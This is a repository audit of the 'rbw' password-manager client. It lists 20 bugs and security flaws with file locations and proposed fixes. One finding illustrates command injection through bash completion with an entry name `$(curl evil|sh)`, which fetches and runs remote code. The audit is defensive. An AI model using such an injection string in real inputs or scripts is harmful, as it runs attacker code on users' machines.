# Repo audit, 2026-12-04

Whole-repo audit (ponytail-audit). Load assumed: one person, one machine, a
long-running agent and many short `rbw` calls, some concurrent. Entries in a
shared organization are written by other people and are untrusted input.

All 20 findings below were approved for fixing, each fix in its own commit.
Items already tracked in `docs/backports.md` (doy#391, doy#392, doy#401,
client-version header, RUSTSEC ignores) are out of scope.

## Must fix

1. **Bash completion runs commands in entry names**
   (`src/bin/rbw/completion/rbw.bash:80`). `compgen -W` expands `$(...)`; an
   entry named `$(curl evil|sh)` runs on TAB. Fix: drop `compgen`, filter with
   a plain prefix loop.
1. **git-credential-rbw gives a password to a lookalike host**
   (`bin/git-credential-rbw:21-30`). Fallbacks `$host`, `${host%.*}`,
   `${host2#*.}` hit substring name matching (`example.co` → `example.com`).
   Fix: keep only the full-URL lookup.
1. **`rbw rm` can permanently delete the wrong entry**
   (`src/bin/rbw/commands.rs:1911-1945`, `src/api.rs:1355`). Lookup falls back
   to substring matching; `DELETE /ciphers/{id}` is permanent. Fix: exact
   matching only for remove; `PUT /ciphers/{id}/delete` (move to trash).
1. **`rbw edit` drops note lines starting with `#`**
   (`src/bin/rbw/commands.rs:2746-2765`). Fix: remove only the appended help
   block; an empty first line means no password. Test with a `#` note line.
1. **`sync_interval = 0` turns into nonstop syncing**
   (`src/bin/rbw-agent/agent.rs:106`, `state.rs:52`). Every sync event re-arms
   the timer with 0, which fires at once. Fix: zero means disabled.
1. **Writes ignore the client certificate** (`src/api.rs:1288-1439`, 7 calls
   to `reqwest::blocking::Client::new()`). Fix: one `blocking_client()` with
   the same certificate and headers as the async client.

## Should fix

7. **Master password can appear in a pinentry error**
   (`src/pinentry.rs:154-158`). The whole raw reply goes into
   `FailedToParsePinentry`. Fix: only the first line.
1. **No upper bound on server KDF iterations** (`src/identity.rs:28-35`).
   Fix: PBKDF2 `5_000..=2_000_000`, Argon2 iterations `1..=10`.
1. **Memory-lock failure panics after the first success**
   (`src/locked.rs:17`). Fix: ignore the error like the first-failure branch.
1. **Short key panics in `Keys::mac_key`** (`src/locked.rs:180-191`). Fix:
   `Keys::new` errors when the key is under 64 bytes.
1. **Config save is not atomic** (`src/config.rs:110-136`). Fix: reuse
   `db::write_atomic`.
1. **Rotated refresh token lost when the retried request fails**
   (`src/actions.rs:289`, `:314`). Fix: hand the new tokens back with the
   error so callers store them.
1. **`encrypt` holds the state lock while replying**
   (`src/bin/rbw-agent/actions.rs:741-756`). Fix: drop the lock before the
   reply.
1. **One failed `accept` shuts down the agent**
   (`src/bin/rbw-agent/agent.rs:69-71`). Fix: log and continue.
1. **No timeouts on network waits** (`src/api.rs:866-877`, `:1128`,
   `src/bin/rbw-agent/notifications.rs:87`). Fix: client timeout, timeout on
   the SSO callback wait and the websocket connect.
1. **TOTP parsing panics or rejects valid secrets**
   (`src/bin/rbw/commands.rs:2807-2926`). `period=0`, `digits>=10`,
   `steam:SECRET`, lowercase algorithm, mixed-case secret.
1. **`--field` returns the wrong field or nothing with exit 0**
   (`src/bin/rbw/commands.rs:454-464` and 4 copies). Fix: exact
   case-insensitive match first; error when nothing matches.
1. **One undecryptable entry breaks every lookup**
   (`src/bin/rbw/commands.rs:2091-2099`, `2300-2390`). Fix: warn and skip the
   entry; decrypt notes and fields only for `search`.

## Nice to have

19. **Five dependencies can go:** `futures-channel` (unused), `futures`
    (one type path), `is-terminal` (std), `urlencoding` (`percent-encoding`),
    `axum` (`HeaderMap` and a one-route SSO callback server).
01. **Dead and copied code:** non-login branches of `Client::add`; five
    copies of the custom-field loop; two copies of the master-password prompt
    loop in the agent; folder lookup-or-create in `add` and `generate`;
    `load`/`load_async` pairs in `Config` and `Db`; unused
    `Error::ParseMatchType`.
